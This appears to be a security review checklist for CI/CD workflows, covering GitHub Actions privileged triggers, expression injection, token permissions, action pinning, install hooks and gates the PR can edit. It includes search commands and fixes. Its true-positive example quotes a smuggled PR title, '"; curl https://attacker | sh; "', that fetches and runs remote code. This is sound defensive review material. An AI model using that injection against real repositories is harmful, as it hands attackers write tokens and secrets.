# Class: cicd

CI/CD and supply chain: workflows run with tokens and secrets, so anything that lets untrusted code or text into a privileged job is a path to the repository and production.

## Check

1. **Privileged triggers.** `pull_request_target` and `workflow_run` run with secrets and a write token. They must never check out or execute the pull request's code (`ref: ${{ github.event.pull_request.head.sha }}` followed by an install or build is the classic bug).
2. **Expression injection.** `${{ github.event.* }}`, `${{ github.head_ref }}`, issue titles, PR bodies, or branch names interpolated directly into a `run:` script. Pass them through `env:` and quote the variable.
3. **Token scope.** Top-level `permissions:` set to the minimum (`contents: read`). `write-all` or broad `contents: write` on jobs that do not need it. `id-token: write` only where OIDC is used, with a tight `sub` condition on the cloud side.
4. **Pinning.** Third-party actions pinned to a full commit SHA. A tag can be moved by whoever controls the action. First-party `actions/*` and `github/*` by tag are a hardening note, not a finding.
5. **Secrets in logs.** Secrets echoed, written to artifacts, or passed on the command line of a step that prints its arguments.
6. **Install hooks.** `preinstall`/`postinstall` in the repo's own or a dependency's `package.json`, and setup scripts run in CI with secrets present.
7. **Deploy steps.** Who can trigger a deploy, from which branch, and whether a fork or an unreviewed branch can reach it.
8. **Gates the PR can edit.** A workflow triggered by `pull_request` runs the copy of itself in the pull request. A risk classifier, label gate, or required check defined there can be rewritten by the very PR it judges, and the edited version runs with the repository's token for same-repo branches. A gate that decides merges belongs in a `pull_request_target` workflow that never checks out PR code, or behind CODEOWNERS review of `.github/`.

## Search starts

```bash
rg -n "pull_request_target|workflow_run" .github/workflows
rg -n "\$\{\{\s*github\.(event|head_ref)" .github/workflows
rg -n "permissions:|write-all|contents:\s*write|id-token" .github/workflows
rg -n "uses:" .github/workflows | rg -v "@[0-9a-f]{40}"
rg -n "\"(pre|post)install\"" -g package.json
rg -n -i "risk|label|auto-?merge" .github/workflows   # then check each gate's trigger
```

## True positive looks like

`.github/workflows/label.yml:21` runs `echo "${{ github.event.pull_request.title }}" | ./classify.sh` under `pull_request_target`. A PR titled `"; curl https://attacker | sh; "` runs with the repository's write token.

## Common false positive

`${{ github.event.pull_request.number }}` or `${{ github.sha }}`: numeric or hex values the attacker cannot shape. And a `pull_request` (not `_target`) workflow from a fork, which runs without secrets.

## Fix and test

Move untrusted values into `env:` and quote them; drop to `contents: read`; pin to SHAs; never run PR code in a privileged trigger. Test: a PR from a test branch with a payload title; assert the job treats it as text.
